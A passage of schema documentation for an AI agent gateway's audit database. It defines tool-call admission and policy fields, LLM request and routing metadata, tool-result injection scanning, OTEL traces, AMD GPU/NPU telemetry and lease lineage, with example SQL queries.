| `admission.engine` | object \| absent | The policy authority's record of the call, absent only with `GAS_POLICY_AUTHORITY=none`: `name` (the authority: `defenseclaw` \| `amd-rules`), `version`, `policy_digest` (the policy that judged, on every verdict, admit included; `admission.policy_digest` is set only on a refusal or hold), `mode` (`enforce`; `observe` on the Claude Code hook's record), `verdict` (`admit` \| `refuse` \| `require_approval`), `reason`, `reachable`, `severity`, `rule_ids`, `would_block` (whether enforcing the verdict stops the call), `latency_ms`, and `evaluation_id` when the engine names its evaluation (DefenseClaw does). Additive: no schema bump. |

Operator filter (D2.2): `scripts/query_refusals.py` —
`admission.decision = 'refuse'` vs `outcome = 'command_error'`.

Containment during an already-admitted call stays `decision=allow` +
`outcome=command_error`.

**Policy authority.** `GAS_POLICY_AUTHORITY` names the one authority whose
verdict is enforced; `admission.engine.name` records it on every call.
`defenseclaw`, the default, asks a DefenseClaw gateway about each call before
the broker commits it, on its Claude Code PreToolUse route; its policy digest
is `sha256:` and the content hash of DefenseClaw's running configuration
(`/health` `provenance.content_hash`), which pins the rule pack.
`amd` asks the AMD rules (`platforms/halo/admission-rules.yaml`,
`ADMISSION_RULES` to override) instead, and its digest is the rules file's.
`none`, for tests, leaves the broker and AXIS as the gates and records no
`admission.engine`. Whatever the authority, the lease checks and their
precedence above are the connector's own.
The optional Claude Code hook (§15) also asks DefenseClaw, and only logs.

### Lease policy and limits

| Field | Type | Description |
|-------|------|-------------|
| `envelope` | string \| omitted | The lease's envelope: `ReadOnly` \| `ExecuteLocal` \| `WriteCapable`. Omitted for a lease without one (root, legacy), which runs under ReadOnly. |
| `policy_digest` | `sha256:<hex>` \| omitted | The AXIS policy the call was given: its envelope's pinned policy, composed with the lease's AXIS capabilities when it has some. Omitted when no policy verified; the call is then refused (`outcome=sandbox_error`). |
| `policy_digest_reason` | string \| omitted | Set only when the call did not get the policy it was meant to, and says why: its turn's lease was minted ReadOnly because the policy of the envelope the turn was given did not verify (`envelope` is then `ReadOnly`), or its lease's own policy did not verify at the call. `policy_digest` is then ReadOnly's, or absent when even ReadOnly did not verify. `mismatch` (the policy does not match its pin), `skipped` (no pin), `unavailable`, `policy_missing`, `capabilities_invalid` (a capability the platform does not define, or a malformed capabilities file), `capabilities_<reason>` (the capabilities file fails its pin). |
| `limits` | object \| omitted | The lease limits the call was given, those of its policy's envelope in the pinned `lease-limits.yaml`: `tasks`, `memory_mb` (no swap), `cpus`. Host AXIS applies them to the lease's cgroup; in the session sandbox the runner applies them to the call. A call they cannot be applied to is refused (`outcome=sandbox_error`) and never runs. Omitted where leases run without limits. |

### `harness`

| Field | Type | Description |
|-------|------|-------------|
| `client` | string \| null | the MCP client's name as it reported it (`claude-code`) |
| `client_version` | string \| null | its version |
| `tool_use_id` | string \| null | Claude Code's id for the call (`_meta["claudecode/toolUseId"]`), the join key to the hook's record (§15); `null` from clients that do not send it |

Values are clipped to 256 characters.

### `result`
| Field | Type | Description |
|-------|------|-------------|
| `exit` | integer \| null | process exit code; `null` when not run |
| `duration_ms` | integer \| null | wall-clock execution time |
| `timed_out` | boolean | true if AXIS killed the command |

---

## 5. SQL queries — tool plane

```sql
-- every audited tool call in a session
SELECT data FROM events WHERE session='cc-3f2a…' AND event='axis.toolcall' ORDER BY id;

-- named refuse (D2) — not a crash, not AXIS contain
SELECT data FROM events WHERE event='axis.toolcall'
  AND json_extract(data, '$.admission.decision') = 'refuse';

-- non-zero after admission (failed pytest AND current-AXIS containment)
SELECT data FROM events WHERE event='axis.toolcall'
  AND json_extract(data, '$.outcome') = 'command_error';

-- reconstruct action order
SELECT json_extract(data, '$.command.seq'),
       json_extract(data, '$.command.argv_redacted')
FROM events WHERE session='cc-3f2a…' AND event='axis.toolcall' ORDER BY id;
```

---

## 6. Inference plane — `llm.*` events (`gateway/inference_plane`)

```
host → proxy → [local Lemonade | frontier gateway] → SQLite llm.request
```

**Privacy:** metadata only (model, timing, token counts, char counts). The raw
prompt and completion text are **never** stored — only their character counts.

### 6.1 `llm.request`

```json
{
  "event": "llm.request",
  "time": 1782887300.421,
  "identity": { "session": "cc-lemon", "user": "<your-user>", "user_source": "<your-user-source>", "tenant": "<your-tenant>", "device_id": "<device-hostname>" },
  "policy": { "id": "inference-proxy", "source": "local-control" },
  "campaign_id": "<root-lease-id>",
  "lease_id": "<acting-lease-id>",
  "attributes": {
    "gen_ai.operation.name": "chat", "gen_ai.provider.name": "lemonade",
    "gen_ai.request.model": "Qwen3-8B-GGUF", "gen_ai.response.model": "Qwen3-8B-GGUF",
    "gen_ai.usage.input_tokens": 41, "gen_ai.usage.output_tokens": 12,
    "gen_ai.response.finish_reasons": ["end_turn"],
    "execution_location": "deskside", "axis.turn": 3
  },
  "request": { "seq": 0, "model": "Qwen3-8B-GGUF", "endpoint": "/v1/messages", "stream": true, "messages": 2, "prompt_chars": 148 },
  "decision": "allow",
  "harness": { "client": null, "client_version": null },
  "routing": { "enabled": false, "reachable": false, "decision": null, "complexity": null, "selected_model": null, "tier": "local", "upstream": "<lemonade-url>", "classify_ms": null, "fallback_reason": "router_off" },
  "gpu": null,
  "result": { "status": 200, "duration_ms": 8421, "prompt_tokens": 41, "completion_tokens": 12, "total_tokens": 53, "completion_chars": 63, "stop_reason": "end_turn", "tokens_measured": true }
}
```

### 6.2 Field reference — `llm.request`

| Field | Type | Description |
|-------|------|-------------|
| `time` | number (epoch s) | written when the call ends; start is `time − result.duration_ms / 1000` |
| `request.seq` | integer | 0-based per session |
| `request.model` | string | model sent upstream: `FRONTIER_MODEL` when escalated, `LEMON_MODEL` on the local translation path (`LEMON_TRANSLATE_LOCAL=1`), else the client's model |
| `request.endpoint` | string | `/v1/messages` or `/v1/chat/completions`; for a refused request (`decision=block`), the path it asked for |
| `request.stream` | boolean | SSE response |
| `request.messages` | integer | message count |
| `request.prompt_chars` | integer | flattened prompt length (not the text) |
| `request.tools_removed` | string[] \| absent | MCP tools the gateway does not serve, taken out of the tool list the model was offered (`GAS_UNGOVERNED_TOOLS=strip`) |
| `request.server_side_removed` | string[] \| absent | With the harness in the session VM (`HARNESS_IN_VM=1`): what was taken out before the request went upstream because it makes the provider act for the harness. `mcp_servers`, `container`, `web_search_options`, and the `type` of each tool that is not a plain one (`custom`, `function`) |
| `decision` | string | `allow` (upstream status < 400) \| `unknown` (upstream error, or no response) \| `block` (with the harness in the session VM, a request other than a message or `count_tokens`, refused on the session channel and not forwarded; `result.status` is `404`) |
| `result.status` | integer | upstream HTTP status; `502` when the upstream could not be reached |
| `result.duration_ms` | integer | wall-clock time |
| `result.prompt_tokens` | integer \| null | input tokens |
| `result.completion_tokens` | integer \| null | output tokens |
| `result.completion_chars` | integer \| null | completion char count |
| `result.stop_reason` | string \| null | model stop reason |
| `result.tokens_measured` | boolean | true when the upstream reported `prompt_tokens` and/or `completion_tokens`; false if both are null. This is **not** node coverage. |
| `result.total_tokens` | integer \| null | `prompt_tokens + completion_tokens` treating a missing side as 0; **null** when neither was reported. |
| `harness.client` / `harness.client_version` | string \| null | MCP client name/version when the unified daemon has seen initialize / a tool call. Join key, **not** a DefenseClaw agent inventory id. |
| `campaign_id`, `lease_id` | string \| omitted | Derived join keys once a lease is bound (§10). On the unified daemon the turn child is minted at classify, before this event, so `lease_id` is **this turn's** child (same lease as the turn's device samples and `axis.toolcall`). `campaign_id` is that lease's root. **Omitted** when unbound (standalone proxy). Observational; the lease graph is the source. |
| `routing.tier` | string | `local` \| `frontier`: where the call actually ran. Always set, router on or off |
| `routing.enabled` | boolean | semantic router configured |
| `routing.reachable` | boolean | router answered; `false` when off, on error or timeout, or with no prompt text |
| `routing.selected_model` | string \| null | model the router recommended; kept when the call stayed local anyway |
| `routing.decision`, `routing.complexity` | string \| null | router labels; `decision` is `forced-frontier` under `LEMON_FORCE_FRONTIER=1` |
| `routing.upstream` | string | base URL the call was sent to |
| `routing.classify_ms` | integer \| null | router round trip |
| `routing.fallback_reason` | string \| null | Why this call did not follow a live classify: `null` (router answered) \| `router_off` \| `router_unreachable` \| `empty_prompt` \| `no_frontier_key` \| `forced_frontier`. Router-off and router-unreachable are distinct. |
| `attributes."gen_ai.request.model"` | string | model the client asked for |
| `attributes."gen_ai.response.model"` | string | same as `request.model` |
| `attributes."gen_ai.provider.name"` | string | `lemonade` \| `frontier` |
| `attributes."gen_ai.usage.input_tokens"`, `…output_tokens` | integer \| null | same as `result.prompt_tokens` / `completion_tokens` |
| `attributes.execution_location` | string | `deskside` \| `cloud`; follows `routing.tier` |
| `attributes."axis.turn"` | integer \| null | turn within the session (§8) |
| `gpu` | object \| null | GPU consumption of this call, local tier only (§9.2) |

**Routing never retries.** The router fails open: off, unreachable, or erroring
means `local`. A frontier recommendation without a frontier key also runs
`local`; `routing.selected_model` still names the frontier model. Those cases
are labelled in `routing.fallback_reason` so router-off and router-unreachable
are not the same row. A failed upstream call is not retried on the other tier;
it is `decision=unknown`.

**Tokens are measured, not estimated.** They are the upstream's reported
usage; `null` when the upstream reports none (`0` on the opt-in local
Anthropic→OpenAI translation path). Total is input + output and is not stored.

### 6.3 SQL queries — inference plane

```sql
-- every LLM call in a session
SELECT data FROM events WHERE session='cc-lemon' AND event='llm.request' ORDER BY id;

-- token spend per model
SELECT json_extract(data, '$.request.model'),
       SUM(CAST(json_extract(data, '$.result.completion_tokens') AS INTEGER))
FROM events WHERE event='llm.request' GROUP BY 1;

-- GPU energy per campaign / lease / user (per-turn: also group attributes.axis.turn)
SELECT campaign_id, lease_id, json_extract(data, '$.identity.user'),
       SUM(json_extract(data, '$.gpu.energy_joules'))
FROM events WHERE event='llm.request' GROUP BY 1, 2, 3;

-- correlate both planes for a session
SELECT json_extract(data, '$.time'), json_extract(data, '$.event')
FROM events WHERE session='cc-lemon' ORDER BY id;

-- tier mix
SELECT json_extract(data, '$.routing.tier'), COUNT(*)
FROM events WHERE event='llm.request' GROUP BY 1;
```

### 6.4 Routing response headers (`x-lemon-*`)

| Header | Value |
|--------|-------|
| `x-lemon-router` | `on` \| `off` |
| `x-lemon-tier` | `local` \| `frontier` |
| `x-lemon-selected-model` | model name |
| `x-lemon-complexity` | e.g. `needs_reasoning:hard` |
| `x-lemon-fallback-reason` | present only when `routing.fallback_reason` is non-null |

### 6.5 Tokenomics record

One `llm.request` is one measured request record. Where each item lives:

| Item | Field |
|------|-------|
| Local or cloud execution | `routing.tier` / `attributes.execution_location` |
| Requested / resolved model | `attributes."gen_ai.request.model"` / `request.model` |
| Input / output / total tokens | `result.prompt_tokens` / `result.completion_tokens` / their sum |
| User | `identity.user` (trust level in `identity.user_source`) |
| Start / completion time, latency | `time − result.duration_ms / 1000` / `time` / `result.duration_ms` |
| Outcome, error | `decision`, `result.status`, `result.stop_reason` |
| Fallback | `routing.fallback_reason`. `no_frontier_key` keeps `routing.selected_model` as the frontier name while `routing.tier=local`. Router off is `router_off`; dead router is `router_unreachable` — those are not the same. |
| Measurement source | `ingest_source`, `identity.device_id`; `result.tokens_measured`; tokens are upstream-reported (exact). GPU joules are `gpu.energy_kind=estimated`. No dollar spend. |
| Sequence | `request.seq` (per session), `event_id` |
| Schema version | `schema_version` |
| Session, turn, piece of work | `identity.session`, `trace_id`, `campaign_id` |
| Workload join | `harness.client` / `harness.client_version` on `llm.request` and `axis.toolcall` |

Not emitted: a DefenseClaw agent-inventory id, MCP-server inventory, spend, or node-level coverage.
One gateway session serves one agent client. `harness.client` is that join, labelled as harness, not as CIS-AGT-01.

### 6.6 `llm.ingress` (`GAS_INGRESS=on`)

One row per tool result, the first time the proxy sees it (the harness
re-sends its history on every request; a result is keyed by `tool_use_id` and
digest). Written before the request is routed. Carries `turn`, the §10 join
fields when a lease is bound, and `ingress`:

| Field | Meaning |
|-------|---------|
| `tool_use_id`, `tool` | The call the result answers and the tool that produced it, from the request's own `tool_use` / `tool_calls` |
| `source_class` | `workspace` when `tool` is in `GAS_WORKSPACE_TOOLS` (default: the gateway's own `mcp__axis__run` and `mcp__axis__session_info`, and the harness's `TodoWrite`, `AskUserQuestion` and `ExitPlanMode`), else `outside` |
| `digest` | `sha256:` of the result's text. The join to `axis.taint` and to `admission.evidence` `ingress` |
| `chars`, `hidden_chars`, `smuggled_chars` | Length; characters a reader would not see (HTML comments, zero-width and bidi controls, tag characters); characters spelled by Unicode tag characters, which the consult reads as the ASCII they spell |
| `scanned_chars`, `truncated` | How much DefenseClaw read (`GAS_INGRESS_SCAN_CHARS`, in 16K-character pieces; a piece DefenseClaw's 200 ms scan cap stops is asked again in 4K pieces); `truncated` when the result was longer |
| `consult` | DefenseClaw's verdict on the text as on a prompt (`producer`, `class`, `verdict`, `reachable`, `severity`, `rule_ids`, `latency_ms`, `policy_digest`, the policy that judged, and `reason` when DefenseClaw did not answer; the worst piece wins), or `null` with `DEFENSECLAW_CONSULT=off`. Command and path rules (`CMD-*`, `PATH-*`) do not count on content: they move to `ignored_rule_ids`, and a verdict that rested only on them has `class` `clean`. A cached verdict is judged again, as a new row, once a newer one shows a different `policy_digest` |
| `withheld` | `class` is `malicious`, `HIGH` or `CRITICAL`: the model got a fixed notice with the digest instead of the result; the rule ids are only here |
| `taint` | Why the result taints the session, empty when it does not: `outside_source`, `consult_veto`, `consult_confirm`, `consult_unreachable`, `unscanned` |

Never the result's text.

### 6.7 `llm.ingress_classified` (`GAS_ROUTER_CHECKS=on`, experimental)

One row per result the router's jailbreak check read in the background: every
result the rules did not withhold, outside ones included. Written when the
verdict is in (or the deadline passed), after the request went on. `ingress`
carries `tool_use_id`, `tool`, `source_class`, `digest` (the join to §6.6 and
`axis.taint`), `classifier` (`producer` `semantic-router`, `verdict`
`flagged` \| `no_flag` \| `no_answer`, the highest `confidence` among flagged
pieces, `pieces` (how many pieces of at most 500 bytes it went to the router
in; null when the deadline passed first), `latency_ms`, and `reason` when there was
no answer that counts), and `taint`: `classifier_flag` or
`classifier_unreachable`, or empty.
Never the result's text.

---

## 7. Privacy — no raw text stored

The inference plane records **metadata only**: model, timing, token counts, and
prompt/completion **character counts**. The raw user prompt and the LLM answer
are never written to the audit DB. (There is deliberately no opt-in to store
them.) The tool plane likewise persists only the **redacted** argv, never the
raw command — see §4.

---

## 8. OTEL envelope + per-turn traces

Every event carries an OTEL-shaped envelope (additive — SQLite is the source of truth).

| Field | Description |
|-------|-------------|
| `event_id` | uuid, globally unique |
| `schema_version` | `"1.2"` on `axis.*` tool-plane events; `"1.1"` on `llm.*` |
| `ingest_source` | `axis-mcp` \| `lemonade-proxy` |
| `trace_id` | 32-hex per-turn trace id |
| `span_id` | 16-hex this event's span |
| `parent_span_id` | turn's root span |
| `resource` | OTEL Resource (service.name, service.namespace, …) |

**Trace model:** one user prompt + all LLM/tool calls it triggers = one `trace_id`.
The inference proxy is the trace authority; it writes to `AXIS_TRACE_STATE`, which
the tool connector reads.

**Session lifecycle events** (`session_start` / `session_end`) bracket the whole
session rather than a single turn, so they carry a **session-scoped** trace: both
share one `trace_id`, each has its own `span_id`, and `parent_span_id` is `null`
(they are roots). Per-turn `trace_id`s above still apply to `request`/`toolcall`
events. `trace_id` and `span_id` are always non-null; `parent_span_id` is `null` only for root spans.

```sql
-- reconstruct one turn (both planes)
SELECT json_extract(data, '$.time'), json_extract(data, '$.event')
FROM events WHERE json_extract(data, '$.trace_id') = '4bf92f…' ORDER BY id;
```

---

## 9. Device telemetry (local AMD APU)

```
amdgpu sysfs → sampleGpu() → llm.request.gpu (per local call, events)
                           → device_samples.gpu_*  (every interval, own chain)
amdgpu gpu_metrics (APU)   → device_samples.npu_*, cpu_power_w, cpu_mhz, throttle
k10temp, /proc, statfs     → device_samples.cpu_temp_c, cpu_busy_percent, mem_*, disk_*, uptime_s
amdgpu ras/, PCIe AER      → device_samples.gpu_ras_*, gpu_aer_*
Lemonade / router /health  → device_samples.lemonade_*, router_*
```

### 9.1 Source

GPU counters come from `sampleGpu()` (`gateway/inference_plane/gpu.js`):
amdgpu **sysfs** under the card's `/sys/class/drm/cardN/device` (vendor
`0x1002`). NPU, CPU power, CPU clock, and throttle come from the
same card's `gpu_metrics` (`gpu_metrics.js`). Node counters, including CPU
temperature (`k10temp`), come from `/proc`, hwmon and statfs
(`host_metrics.js`). No ROCm, no root. An unreadable counter is `null`.
`GPU_TELEMETRY=off` stops every amdgpu read; the node counters are still
sampled.

| Field | Source (hwmon label on Strix Halo) |
|-------|-----------------------------------|
| `busy_percent` | `gpu_busy_percent` |
| `vram_*_bytes` / `gtt_*_bytes` | `mem_info_vram_*` / `mem_info_gtt_*` |
| `power_w` | `hwmon/power1_average` (`PPT`), µW ÷ 1e6 |
| `temp_c` | `hwmon/temp1_input` (`edge`), m°C ÷ 1000 |
| `sclk_mhz` | `hwmon/freq1_input` (`sclk`), Hz ÷ 1e6 |
| `throttle`, `npu_*`, `cpu_power_w`, `cpu_mhz` | `gpu_metrics`, APU layout (format 3.0) only |
| `cpu_temp_c` | `k10temp` hwmon `temp1_input` (Tctl); else the hottest `gpu_metrics` core temperature |
| `cpu_busy_percent` | `/proc/stat` |
| `mem_*_bytes` | `/proc/meminfo` |
| `disk_*_bytes` | statfs of the ledger's directory |
| `uptime_s` | `/proc/uptime` |
| `gpu_ras_ue` / `gpu_ras_ce` | sum of `ras/<block>_err_count` (`ue:` / `ce:`) over IP blocks; only where amdgpu RAS is enabled |
| `gpu_aer_cor` / `gpu_aer_nonfatal` / `gpu_aer_fatal` | `TOTAL_ERR_*` in the card's `aer_dev_correctable` / `aer_dev_nonfatal` / `aer_dev_fatal` |
| `lemonade_*` | `GET <LEMON_UPSTREAM>/api/v1/health` (`model_loaded`) |
| `router_*` | `GET <SEMANTIC_ROUTER_URL>/health`, only with `LEMON_ROUTER=on` |

**On an APU:** `power_w` is APU **package** power (GFX + CPU + SoC);
`cpu_power_w` is the CPU cores' share of it. Model weights live in **GTT**
(shared memory); VRAM is the BIOS carve-out. `busy_percent` covers the whole
GPU.

### 9.2 `llm.request.gpu`

Local tier only; `null` on frontier. Sampled before the call and after it ends.
The parent `llm.request` join keys are §6.2. On the unified daemon the turn
child is minted at classify, so this block is attributed to **this turn's** lease.

```json
"gpu": { "busy_percent": 99, "busy_percent_avg": 99,
         "vram_used_bytes": 389914624, "vram_total_bytes": 536870912,
         "gtt_used_bytes": 44854669312, "gtt_total_bytes": 101139496960,
         "power_w": 84.07, "power_avg_w": 84.076, "energy_joules": 526.06,
         "energy_kind": "estimated",
         "temp_c": 46, "sclk_mhz": 2887 }
```

| Field | Type | Description |
|-------|------|-------------|
| `busy_percent` / `busy_percent_avg` | integer \| null | % at end / mean of start and end |
| `vram_used_bytes` / `vram_total_bytes` | integer \| null | VRAM at end, bytes |
| `gtt_used_bytes` / `gtt_total_bytes` | integer \| null | GTT at end, bytes |
| `power_w` / `power_avg_w` | number \| null | W at end / mean of start and end |
| `energy_joules` | number \| null | J, `power_avg_w × duration` |
| `energy_kind` | string \| null | `estimated` when `energy_joules` is present (avg power × duration, not a meter). No price-catalog dollars. |
| `temp_c` | number \| null | °C at end |
| `sclk_mhz` | integer \| null | GFX clock at end |

### 9.3 `device_samples`

One row per `DEVICE_SAMPLE_INTERVAL_MS` from the unified gateway, call or no call,
appended by the ledger sink: the whole node at that tick. The node service
(`gateway/device_daemon.js`, installed by `platforms/halo/install_service.sh`)
writes the same rows while no gateway runs, with `source=service` and no lease
attribution. While both run, the node is sampled twice: a node-level series or
energy total uses one `source` (`service` when installed). A ledger table, not
events, and **not** on the authority graph: a sample does not mint, bind, or
attest a lease. A column whose source is missing on this node is NULL (no
AMD GPU: `gpu_*`; no APU `gpu_metrics`: `npu_*`, `cpu_power_w`, `cpu_mhz`,
`throttle`; no `k10temp` and no core temperature: `cpu_temp_c`).

The table is an append-only chain: `data` holds every column as JSON, and its
`prev_hash` is sha256 of the previous row's `data` (genesis `null`), as in
`events`. A lost sample is logged and skipped; it does not turn the sink's
`ok()` false.

`lease_id`, `campaign_id`, and `user` are attribution, written into `data`
(so the chain covers them) and copied to indexed columns, the same rule as
`events.campaign_id` / `events.lease_id` (§10). When a lease is bound, each
tick copies `lease_id` (the acting turn child) and `user` from identity. On
the unified daemon that child is minted at classify, before inference, so
samples during a turn match that turn's `llm.request` and `axis.toolcall`.
Idle ticks after bind keep that child until the next classify; still
attribution, not a grant.
`campaign_id` is derived from the lease row (root `lease_id`), never from
`AXIS_CAMPAIGN_ID`. Unbound ticks (idle before session start, standalone
proxy) leave `lease_id` / `campaign_id` NULL; `user` may still be present.
Per-call / per-turn energy is `llm.request.gpu` (§9.2), which carries the same
join keys on the event once bound.

| Field | Type | Description |
|-------|------|-------------|
| `time` | number | epoch s |
| `device_id` | string \| null | `identity.device_id` |
| `interval_s` | number | sampling interval in force |
| `source` | string \| null | `gateway` (unified gateway) or `service` (node service); NULL on rows written before the column existed |
| `gpu_busy_percent`, `gpu_vram_*`, `gpu_gtt_*`, `gpu_power_w`, `gpu_temp_c`, `gpu_sclk_mhz` | as §9.2 | at sample time |
| `throttle` | string \| null | reasons throttled since the previous row (on an APU, package-wide: power limits and CPU/GPU/SoC temperature), comma-separated (`prochot`, `spl`, `fppt`, `sppt`, `thm_core`, `thm_gfx`, `thm_soc`); `""` none; `null` on the first row or without `gpu_metrics` |
| `npu_busy_percent` | integer \| null | NPU busy %, mean over NPU columns |
| `npu_power_w` | number \| null | NPU power, W |
| `cpu_busy_percent` | integer \| null | share of CPU time not idle since the previous row (OTel `system.cpu.utilization`); `null` on the first row |
| `cpu_power_w` | number \| null | CPU cores' power, W |
| `cpu_temp_c` | number \| null | CPU temperature (Tctl), °C |
| `cpu_mhz` | integer \| null | mean CPU core clock, MHz |
| `mem_used_bytes` / `mem_total_bytes` | integer \| null | system memory; used = total − available |
| `disk_used_bytes` / `disk_total_bytes` | integer \| null | filesystem holding `AUDIT_DB` |
| `uptime_s` | integer \| null | seconds since boot |
| `gpu_ras_ue` / `gpu_ras_ce` | integer \| null | uncorrectable / correctable GPU RAS errors, total since the driver loaded; NULL without RAS (most APUs) |
| `gpu_aer_cor` / `gpu_aer_nonfatal` / `gpu_aer_fatal` | integer \| null | PCIe AER errors reported by the GPU, total since boot; NULL without AER |
| `lemonade_up` | integer \| null | `1` the local runtime answered its health check this tick, `0` it did not (refused, timeout, non-2xx); NULL with `RUNTIME_HEALTH=off` |
| `lemonade_ms` | number \| null | health check latency, ms; NULL when down |
| `lemonade_model` | string \| null | `model_loaded` from the health answer; NULL when none is loaded |
| `router_up` / `router_ms` | integer / number \| null | the same for the semantic router; NULL when `LEMON_ROUTER` is not `on` (not configured is not down) |
| `lease_id` | string \| null | attribution (this turn's child once classified; NULL if unbound) |
| `campaign_id` | string \| null | attribution (root `lease_id`); NULL if unbound or the lease row is missing |
| `user` | string \| null | attribution (`identity.user` at this tick) |

Report and chain check: `AUDIT_DB=… node scripts/device_samples_report.mjs [minutes]`.

### 9.4 Configuration

| Var | Default | Meaning |
|-----|---------|---------|
| `GPU_TELEMETRY` | `on` | `off` drops `llm.request.gpu` and every amdgpu read in `device_samples` (`gpu_*`, `npu_*`, `cpu_power_w`, `cpu_mhz`, `throttle` are NULL) |
| `DEVICE_SAMPLE_INTERVAL_MS` | `30000` | `device_samples` interval; `0` disables the sampler |
| `GPU_SYSFS_PATH` | auto | pin the card `device/` dir |
| `RUNTIME_HEALTH` | `on` | `off`: no health checks; `lemonade_*` and `router_*` are NULL |
| `LEMONADE_HEALTH_URL` | `<LEMON_UPSTREAM>/api/v1/health` | Lemonade health URL |
| `RUNTIME_HEALTH_TIMEOUT_MS` | `2000` | per health check; a check still out at the next tick skips that tick |

### 9.5 SQL queries

```sql
-- GPU energy and output tokens per tier
SELECT json_extract(data, '$.routing.tier'),
       SUM(json_extract(data, '$.gpu.energy_joules')),
       SUM(json_extract(data, '$.result.completion_tokens'))
FROM events WHERE event='llm.request' GROUP BY 1;

-- node per minute, last hour
SELECT CAST(time/60 AS INTEGER)*60, AVG(gpu_busy_percent), AVG(cpu_busy_percent),
       AVG(npu_busy_percent), AVG(gpu_power_w), MAX(gpu_temp_c), MAX(cpu_temp_c)
FROM device_samples WHERE time > strftime('%s','now') - 3600 GROUP BY 1;

-- package energy over a window (J)
SELECT SUM(gpu_power_w * interval_s) FROM device_samples WHERE time BETWEEN :t0 AND :t1;

-- utilization per campaign / lease / user (attribution, not a grant)
SELECT campaign_id, lease_id, user,
       AVG(gpu_busy_percent), AVG(cpu_busy_percent), SUM(gpu_power_w * interval_s)
FROM device_samples WHERE campaign_id IS NOT NULL GROUP BY 1, 2, 3;
```

---

*Source: `stack/gateway/tool_plane/sqlite_events.js` (tool plane),
`stack/gateway/tool_plane/disposition.js` (`admission.*` + joint table),
`stack/gateway/inference_plane/sqlite_events.js` (inference plane),
`stack/gateway/inference_plane/gpu.js` (GPU counters, `llm.request.gpu`),
`stack/gateway/inference_plane/device_sampler.js` + `gpu_metrics.js` + `host_metrics.js` + `stack/shared/device_samples.js` (`device_samples`),
`stack/shared/identity_utils.js` (identity),
`stack/shared/lineage.js` / `stack/shared/sqlite_sink.js` (D1 references + prev_hash),
`stack/shared/lease_authority.js` (D3 lease graph),
`stack/shared/state_namespace.js` (M1 lease workspace + envelopes),
`stack/scripts/two_tree_poster.mjs` (D4 poster harness),
`stack/scripts/state_isolation_demo.mjs` (M1 isolation demo),
`stack/scripts/policy_digest_demo.mjs` (H0.1 agreed-digest door).*

---

## 10. Authority lineage (schema 1.1)

D1 froze **identity and authority references**. Those identifiers do not change
on 1.2. Classification (`admission.*`, `outcome`, `block_reason`) is §4 / §11.

**On every `axis.toolcall`:** `campaign_id`, `node_id`, `parent_node_id` (null at a
root), `lease_id`, `lease_epoch`, `actor`, `principal`. A toolcall must not omit
`lease_id` (including `mcp_probe`). D1 stamps `actor` and `principal` with the same
value; they remain two fields. `campaign_id` equals the **root** `lease_id`.

The broker **derives** `campaign_id` from the presented `lease_id` (the lease
row's `campaign_id`, written at mint as the root id and never updated).
`AXIS_CAMPAIGN_ID` is a claim to check, not a field to store. A child may omit
the claim. Divergence is `axis.lineage.campaign_mismatch` (§3.3.1). If the
presented id is not in `leases`, the refuse is `unknown_lease` and
`campaign_id` is NULL — there is no root to derive, so this is not a mismatch.

On the unified daemon, `commitTurnChild` runs at classify (before route/upstream),
so `llm.request`, device samples, and `axis.toolcall` share **this turn's**
child. `run` mints only if that turn has no child yet (classify off or failed).

**On `axis.session_start` / `axis.session_end`:** the same §10 fields, once a
lease is bound, so a campaign query includes the bookends.

**Lease row** (`leases` table, same `AUDIT_DB`): `lease_id`, `parent_lease_id`,
`campaign_id` (root `lease_id`, derived at mint, never updated),
`lease_epoch`, `state` (`ACTIVE` \| `DRAINING` \| `REVOKED` \| `COMPLETING` \|
`COMPLETED` \| `EXPIRED`), `expiry` (epoch seconds: the root's is now + TTL,
slid by each admitted call; a child's is never later than its parent's).
Reserved null `scope` / `budget` / `depth`.
(`lease_id`, `lease_epoch`) is the authority snapshot later evidence and hardware
attestation attach to — not the toolcall. `state` lives on the lease row, not on
every `axis.toolcall`. The parent chain is the ground truth; `campaign_id` is
the join key. Drift vs the walk is a reconciliation failure, not a second
source of authority.

**Derived attribution columns** (same rule everywhere they appear): indexed
join, not evidence. Do not `json_extract` on the hot path. Do not rewrite
historical `data` (that would break `prev_hash`). The columns are **not** in
the tamper-evident chain (`prev_hash` hashes `data`). Verification and
attestation re-read `data` (or walk `leases.parent_lease_id`).

| Table | Columns | Source of the copy |
|-------|---------|--------------------|
| `events` | `campaign_id`, `lease_id` | copied from event JSON |
| `authority_history` | `campaign_id` | join copy; evidence is `data` |
| STATE (`lease_commands`, `handles`, `envelopes`, `publish_grants`, `publish_exports`) | `campaign_id` | derived at write from the lease row; backfilled on open |
| `device_samples` | `lease_id`, `campaign_id`, `user` | copied from the row's `data`, written at the tick |

Device ticks still do not mint or attest a lease. Ticks before bind
(and the standalone proxy) stay NULL. After bind they carry the
currently bound lease: the root until the first classify, then this
turn's child, including idle time until the next classify. That is
correlation, not authority.
Per-task GPU energy is `llm.request` (`gpu` + `attributes."axis.turn"`), which
uses the event indexes once a lease is bound.

Open migrates NULL `events.campaign_id` / `events.lease_id` from
`json_extract(data, …)` once, without touching `data`. Pre-lineage rows
(old session bookends with no field in JSON) stay NULL.

**Join story (why these keys exist, Halo):** [`CAMPAIGN_JOIN.md`](./CAMPAIGN_JOIN.md).

**Join keys (do not collapse):**

| Key | Meaning |
|-----|---------|
| `campaign_id` | Whole piece of work (root `lease_id`) |
| `lease_id` | Acting lease on this row. On `axis.toolcall` and `llm.request`: whose authority ran (this turn's child on the unified daemon). On `device_samples`: attribution only — the lease bound at the tick, not a grant. |
| `trace_id` | One user turn, both planes (§8) |
| `command_id` | One apply-once action |
| `handle_id` | One accepted run |
| `identity.session` | Conversation, not a capability |

Several leases share a session. A campaign outlives a session.

**Three lineages**

| Lineage | Fields | Answers |
|---------|--------|---------|
| Tracing (OTEL) | `trace_id`, `span_id`, `parent_span_id` | What operation caused this operation? |
| Node | `node_id`, `parent_node_id` | Who delegated to whom? |
| Lease | `lease_id`, `parent_lease_id` | Whose authority was used, and (from D3) why revocation cascades? |

`identity.session` still only **joins** rows. It is not a capability.

```sql
-- this tree vs a sibling (D4 shape)
WITH RECURSIVE tree(lease_id) AS (
  SELECT lease_id FROM leases WHERE lease_id = :root
  UNION ALL
  SELECT l.lease_id FROM leases l JOIN tree t ON l.parent_lease_id = t.lease_id
)
SELECT * FROM tree;

-- campaign_id must match the walk (reconciliation; mint writes, never updates)
WITH RECURSIVE walk(lease_id, root) AS (
  SELECT lease_id, lease_id FROM leases WHERE parent_lease_id IS NULL
  UNION ALL
  SELECT l.lease_id, w.root FROM leases l JOIN walk w ON l.parent_lease_id = w.lease_id
)
